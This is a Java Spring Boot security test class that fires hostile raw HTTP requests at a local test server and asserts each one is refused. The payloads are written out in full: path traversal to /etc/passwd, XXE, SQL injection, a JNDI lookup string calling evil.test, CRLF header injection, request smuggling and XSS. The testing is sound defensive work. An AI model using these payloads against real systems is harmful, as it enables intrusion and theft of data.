package com.intermond.security;

import static org.assertj.core.api.Assertions.assertThat;

import com.intermond.TestcontainersConfiguration;
import com.intermond.port.AiAnalyzer;
import com.intermond.service.SyncCoordinator;
import java.io.IOException;
import java.net.Socket;
import java.nio.charset.StandardCharsets;
import java.util.List;
import java.util.regex.Pattern;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;
import org.mockito.Mockito;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.boot.test.web.server.LocalServerPort;
import org.springframework.context.annotation.Import;
import org.springframework.jdbc.core.JdbcTemplate;
import org.springframework.test.context.bean.override.mockito.MockitoBean;

/** What anyone on the internet could send, byte by byte to a real server: browsers and clients would repair these requests. */
@Import(TestcontainersConfiguration.class)
@SpringBootTest(webEnvironment = SpringBootTest.WebEnvironment.RANDOM_PORT, properties = {"CLIENT_ID=test-client",
        "CLIENT_SECRET=test-secret", "TENANT_ID=test-tenant", "ANTHROPIC_API_KEY=test-key", "GRAPH_CLIENT_STATE=shared-secret"})
class AnonymousAttackTest {

    private static final String WEBHOOK = "/graph/notifications";

    @LocalServerPort
    private int port;
    @Autowired
    private JdbcTemplate sql;
    @MockitoBean
    private AiAnalyzer analyzer;
    @MockitoBean
    private SyncCoordinator syncs;

    @ParameterizedTest
    @ValueSource(strings = {"/", "/fleet", "/app-manager", "/APP-MANAGER", "/app-manager/", "/app-manager.json", "//app-manager",
            "/./app-manager", "/login/../app-manager", "/login/..;/app-manager", "/login;/../app-manager", "/static/..;/app-manager",
            "/static/%2e%2e/app-manager", "/static/..%2fapp-manager", "/app-manager;.js", "/app-manager%00", "/app-manager%0a",
            "/app%2dmanager", "/%61pp-manager", "/graph/notifications/../../app-manager", "/app-manager?x=/login",
            "/app-manager#/static/", "/login/app-manager", "/oauth2/../app-manager", "\\app-manager", "/app-manager%20",
            "/actuator", "/actuator/env", "/actuator/heapdump", "/actuator/mappings", "/actuator/beans", "/actuator/loggers",
            "/actuator/shutdown", "/actuator/prometheus", "/actuator/health/../env", "/actuator/health/..;/env", "/actuator/health;/../env",
            "/actuator/health/db", "/h2-console", "/console", "/swagger-ui.html", "/v3/api-docs", "/graphql", "/admin", "/phpinfo.php",
            "/.env", "/.git/config", "/application.properties", "/static/../application.properties", "/static/%2e%2e/application.properties",
            "/static/..%2fapplication.properties", "/static/..%252fapplication.properties", "/static/..;/application.properties",
            "/static/....//application.properties", "/static/..%5capplication.properties", "/static/%c0%ae%c0%ae/application.properties",
            "/static/../templates/login.html", "/static//etc/passwd", "/static/file:/etc/passwd", "/WEB-INF/web.xml", "/META-INF/MANIFEST.MF",
            "/static/../../../../../../etc/passwd", "/db/migration/V1__schema.sql", "/static/", "/static"})
    void hiddenAddresses_showNothing(String path) throws IOException {
        String answer = get(path);

        assertThat(status(answer)).as(answer).isBetween(300, 499);
        assertThat(answer).doesNotContain("spring.", "root:", "CREATE TABLE", "th:text", "[core]", "\"status\"", "Accounts");
        assertRevealsNothing(answer);
    }

    @ParameterizedTest
    @ValueSource(strings = {"TRACE", "TRACK", "PUT", "DELETE", "PATCH", "CONNECT", "PROPFIND", "HACK", "OPTIONS"})
    void otherMethods_areRefused(String method) throws IOException {
        for (String path : List.of("/app-manager", "/login", WEBHOOK)) {
            String answer = send(method, path, "X-Secret: echo-me\r\n", "");
            assertThat(answer).as(path).doesNotContain("echo-me");
            assertThat(status(answer)).as(path).isGreaterThanOrEqualTo(method.equals("OPTIONS") ? 200 : 300)
                    .isNotEqualTo(500);
            assertRevealsNothing(answer);
        }
    }

    /** A form can ask Spring to treat a POST as another method; a POST from another site has no token. */
    @ParameterizedTest
    @ValueSource(strings = {"", "_csrf=x&", "_method=GET&", "_csrf=&_method=DELETE&"})
    void postsWithoutARealToken_areRefused(String start) throws IOException {
        String answer = send("POST", "/team/tolerance", "Content-Type: application/x-www-form-urlencoded\r\nOrigin: https://evil.test\r\n",
                start + "percent=100");

        assertThat(status(answer)).isIn(302, 403);
        assertThat(sql.queryForObject("select count(*) from settings", Integer.class)).isZero();
        assertRevealsNothing(answer);
    }

    @Test
    void otherSites_getNoAccessThroughTheBrowser() throws IOException {
        String answer = send("OPTIONS", "/prompt", "Origin: https://evil.test\r\nAccess-Control-Request-Method: POST\r\n", "");

        assertThat(answer).doesNotContainIgnoringCase("Access-Control-Allow");
    }

    @ParameterizedTest
    @ValueSource(strings = {"/login", "/static/app.js", "/static/style.css", "/app-manager", "/nothing", "/actuator/health", "/static/nothing"})
    void everyAnswer_tellsTheBrowserToProtectThePage(String path) throws IOException {
        assertThat(get(path)).contains("X-Content-Type-Options: nosniff", "X-Frame-Options: DENY", "Referrer-Policy: same-origin",
                        "Content-Security-Policy: default-src 'self'; base-uri 'none'; form-action 'self' https://login.microsoftonline.com; "
                                + "frame-ancestors 'none'; object-src 'none'")
                .doesNotContain("unsafe-inline", "Server:", "X-Powered-By");
    }

    @Test
    void overHttps_theBrowserIsToldToStayOnHttps() throws IOException {
        assertThat(get("/login", "X-Forwarded-Proto: https\r\n")).contains("Strict-Transport-Security: max-age=31536000");
    }

    @Test
    void theSessionCookie_isHiddenFromScriptsAndOtherSites_andNeverInTheAddress() throws IOException {
        String answer = get("/");

        assertThat(answer).containsPattern("Set-Cookie: JSESSIONID=[0-9A-F]{32}; Path=/; HttpOnly; SameSite=Lax")
                .doesNotContain(";jsessionid");
        assertThat(get("/login")).doesNotContain(";jsessionid");
    }

    /** An attacker could otherwise give a victim a session id, wait for the sign-in and use it too. */
    @Test
    void aSessionIdChosenByAnAttacker_isNotUsed() throws IOException {
        String chosen = "A".repeat(32);

        assertThat(get("/", "Cookie: JSESSIONID=" + chosen + "\r\n")).contains("Set-Cookie: JSESSIONID=")
                .doesNotContain("JSESSIONID=" + chosen);
        assertThat(get("/;jsessionid=" + chosen)).doesNotContain("JSESSIONID=" + chosen);
    }

    /** State stops a forged sign-in, nonce a copied token, and the code challenge a stolen code. */
    @Test
    void signIn_isProtectedAgainstForgedAndStolenAnswers() throws IOException {
        String answer = get("/oauth2/authorization/entra");

        assertThat(location(answer)).startsWith("https://login.microsoftonline.com/test-tenant/oauth2/v2.0/authorize?")
                .contains("response_type=code", "&state=", "&nonce=", "&code_challenge=", "code_challenge_method=S256")
                .doesNotContain("test-secret");
    }

    @ParameterizedTest
    @ValueSource(strings = {"", "?code=x", "?code=x&state=y", "?error=access_denied&error_description=<script>alert(1)</script>&state=y",
            "?code=x&state=y&iss=https://evil.test"})
    void forgedSignInAnswers_signNobodyIn(String query) throws IOException {
        String answer = get("/login/oauth2/code/entra" + query);

        assertThat(status(answer)).isLessThan(500);
        assertThat(answer).doesNotContain("<script>alert", "invalid_request", "authorization_request_not_found");
        Mockito.verifyNoInteractions(syncs);
    }

    @ParameterizedTest
    @ValueSource(strings = {"/oauth2/authorization/evil", "/oauth2/authorization/", "/oauth2/authorization/entra/../evil",
            "/oauth2/authorization/entra?redirect_uri=https://evil.test", "/login?continue=https://evil.test", "/logout"})
    void signIn_neverLeadsToAnotherSite(String path) throws IOException {
        assertThat(get(path)).doesNotContain("evil.test");
    }

    @Test
    void lineBreaksInParameters_addNoHeaders() throws IOException {
        for (String path : List.of("/login?x=%0d%0aSet-Cookie:%20evil=1", "/%0d%0aSet-Cookie:%20evil=1", "/fleet?x=%0d%0aSet-Cookie:%20evil=1")) {
            assertThat(get(path)).doesNotContainPattern("(?m)^Set-Cookie: evil");
        }
        String answer = send("POST", WEBHOOK + "?validationToken=a%0d%0aSet-Cookie:%20evil=1", "", "");
        assertThat(answer.split("\r\n\r\n", 2)[0]).doesNotContain("evil");
    }

    /** The one place that repeats what anybody sends. As plain text a browser does not run it. */
    @Test
    void theAddressCheckOfMicrosoft_canNotBeUsedToShowAPage() throws IOException {
        String answer = send("POST", WEBHOOK + "?validationToken=%3Cscript%3Ealert(1)%3C/script%3E", "", "");

        assertThat(answer).contains("Content-Type: text/plain", "X-Content-Type-Options: nosniff");
        assertThat(send("POST", WEBHOOK + "?validationToken=%3Cscript%3E", "Accept: text/html\r\n", "")).doesNotContain("<script>");
        assertThat(status(send("GET", WEBHOOK + "?validationToken=x", "", ""))).isGreaterThanOrEqualTo(300);
    }

    @ParameterizedTest
    @ValueSource(strings = {"{\"value\":[{\"subscriptionId\":\"s1\",\"clientState\":\"\"}]}", "{\"value\":[{\"subscriptionId\":\"' OR 1=1 --\",\"clientState\":\"x\"}]}",
            "{\"value\":[{\"subscriptionId\":\"s1\",\"clientState\":\"SHARED-SECRET\"}]}", "{\"value\":[{\"subscriptionId\":\"s1\",\"clientState\":[\"shared-secret\"]}]}",
            "{\"value\":[{\"@class\":\"javax.naming.InitialContext\",\"clientState\":\"${jndi:ldap://evil.test/a}\"}]}",
            "{\"value\":\"shared-secret\"}", "{\"value\":[{\"subscriptionId\":\"\\u0000\",\"clientState\":\"shared-secret\"}]}", "null", "\"x\"", "\uFEFF{}"})
    void forgedNotifications_startNothing(String body) throws IOException {
        String answer = json(body);

        assertThat(status(answer)).isBetween(200, 499);
        assertRevealsNothing(answer);
        Mockito.verifyNoInteractions(syncs);
    }

    /** This address reads a body before it knows who sent it, so big ones could fill the memory of the server. */
    @Test
    void hugeOrDeepNotifications_areRefused() throws IOException {
        assertThat(status(json("{\"value\":[" + "{},".repeat(1_000_000) + "{}]}"))).isBetween(300, 499);
        assertThat(status(json("{\"value\":[{\"clientState\":\"" + "x".repeat(2_000_000) + "\"}]}"))).isBetween(300, 499);
        assertThat(status(json("[".repeat(100_000)))).isBetween(300, 499);
        assertThat(status(json("{\"value\":" + "[".repeat(2_000) + "]".repeat(2_000) + "}"))).isBetween(300, 499);
    }

    @Test
    void xmlAndUnknownContent_areRefused() throws IOException {
        String xxe = "<?xml version=\"1.0\"?><!DOCTYPE x [<!ENTITY e SYSTEM \"file:///etc/passwd\">]><value>&e;</value>";
        for (String type : List.of("application/xml", "text/xml", "application/x-java-serialized-object", "text/plain", "x")) {
            String answer = send("POST", WEBHOOK, "Content-Type: " + type + "\r\n", xxe);
            assertThat(status(answer)).as(type).isBetween(300, 499);
            assertThat(answer).doesNotContain("root:");
        }
    }

    @Test
    void hugeFormsAndHeaders_areRefused() throws IOException {
        assertThat(status(send("POST", "/prompt", "Content-Type: application/x-www-form-urlencoded\r\n", "prompt=" + "x".repeat(3_000_000))))
                .isBetween(400, 499);
        assertThat(status(get("/login", "X-Long: " + "x".repeat(60_000) + "\r\n"))).isBetween(400, 499);
        assertThat(status(get("/" + "x".repeat(60_000)))).isBetween(400, 499);
        assertThat(status(get("/login"))).isEqualTo(200);
    }

    /** Two lengths, or a length and chunks, make a proxy and the server disagree about where a request ends. */
    @ParameterizedTest
    @ValueSource(strings = {"Content-Length: 5\r\nContent-Length: 6\r\n", "Content-Length: -1\r\n", "Content-Length: x\r\n",
            "Transfer-Encoding: chunked\r\nTransfer-Encoding: x\r\n", "Transfer-Encoding: xchunked\r\n", "Bad line\r\n", "Host: other\r\n"})
    void smuggledRequests_areRefused(String headers) throws IOException {
        String answer = raw("POST /login HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n" + headers + "\r\n0\r\n\r\nGET /app-manager HTTP/1.1\r\n\r\n");

        assertThat(status(answer)).isBetween(400, 501);
        assertThat(answer).containsOnlyOnce("HTTP/1.1 ");
        assertRevealsNothing(answer);
    }

    @ParameterizedTest
    @ValueSource(strings = {"GET\r\n\r\n", "GET /<script> HTTP/1.1\r\nHost: x\r\n\r\n", "GET / HTTP/1.1\r\n\r\n", "GET / HTTP/9.9\r\nHost: x\r\n\r\n",
            "GET /%zz HTTP/1.1\r\nHost: x\r\n\r\n", "GET /login?x=%zz HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n", "\0\0\0\0\r\n\r\n",
            "GET http://evil.test/app-manager HTTP/1.1\r\nHost: evil.test\r\nConnection: close\r\n\r\n"})
    void brokenRequests_revealNothing(String request) throws IOException {
        String answer = raw(request);

        if (!answer.isEmpty()) {
            assertThat(status(answer)).isNotEqualTo(500).isNotEqualTo(200).as(request);
            assertRevealsNothing(answer);
        }
    }

    @Test
    void health_saysOnlyThatItRuns() throws IOException {
        assertThat(get("/actuator/health", "Accept: application/json\r\n")).contains("\"status\":\"UP\"").doesNotContain("components", "details", "PostgreSQL", "diskSpace");
    }

    private static void assertRevealsNothing(String answer) {
        assertThat(answer).doesNotContain("Apache Tomcat", "at com.intermond", "at org.springframework", "Exception", "java.lang", "Whitelabel",
                "test-secret", "shared-secret", "SQL");
    }

    private String json(String body) throws IOException {
        return send("POST", WEBHOOK, "Content-Type: application/json\r\n", body);
    }

    private String get(String path) throws IOException {
        return get(path, "");
    }

    private String get(String path, String headers) throws IOException {
        return raw("GET " + path + " HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n" + headers + "\r\n");
    }

    private String send(String method, String path, String headers, String body) throws IOException {
        return raw(method + " " + path + " HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n" + headers + "Content-Length: "
                + body.getBytes(StandardCharsets.UTF_8).length + "\r\n\r\n" + body);
    }

    /** Reads until the server closes. It may refuse a long body early, and then the rest can not be written. */
    private String raw(String request) throws IOException {
        try (Socket socket = new Socket("localhost", port)) {
            socket.setSoTimeout(25_000);
            Thread writer = new Thread(() -> {
                try {
                    socket.getOutputStream().write(request.getBytes(StandardCharsets.UTF_8));
                } catch (IOException e) {
                    // refused early
                }
            });
            writer.setDaemon(true);
            writer.start();
            var answer = new java.io.ByteArrayOutputStream();
            try {
                socket.getInputStream().transferTo(answer);
            } catch (IOException e) {
                // closed while we were still writing; what came before counts
            }
            return answer.toString(StandardCharsets.UTF_8);
        }
    }

    private static int status(String answer) {
        var line = Pattern.compile("^HTTP/1\\.1 (\\d{3})").matcher(answer);
        assertThat(line.find()).as("an HTTP answer, not: " + answer).isTrue();
        return Integer.parseInt(line.group(1));
    }

    private static String location(String answer) {
        var line = Pattern.compile("(?m)^Location: (.*?)\r?$").matcher(answer);
        assertThat(line.find()).as(answer).isTrue();
        return line.group(1);
    }
}
